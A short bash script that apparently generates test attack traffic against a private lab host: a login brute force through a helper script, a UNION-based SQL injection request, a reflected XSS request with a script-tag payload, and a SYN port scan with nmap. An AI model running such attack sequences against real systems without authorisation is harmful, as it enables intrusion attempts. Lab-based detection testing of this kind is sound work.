#!/bin/bash
T=192.168.56.102
echo "[1] web brute force";  python3 login_attack.py brute 8 0; sleep 5
echo "[2] SQL injection";    curl -s -o /dev/null "http://$T/?id=1%20UNION%20SELECT%201,2--"; sleep 5
echo "[3] XSS";              curl -s -o /dev/null -g "http://$T/?q=%3Cscript%3Ealert(1)%3C/script%3E"; sleep 5
echo "[4] port scan";        sudo nmap -sS -p 1-1000 $T > /dev/null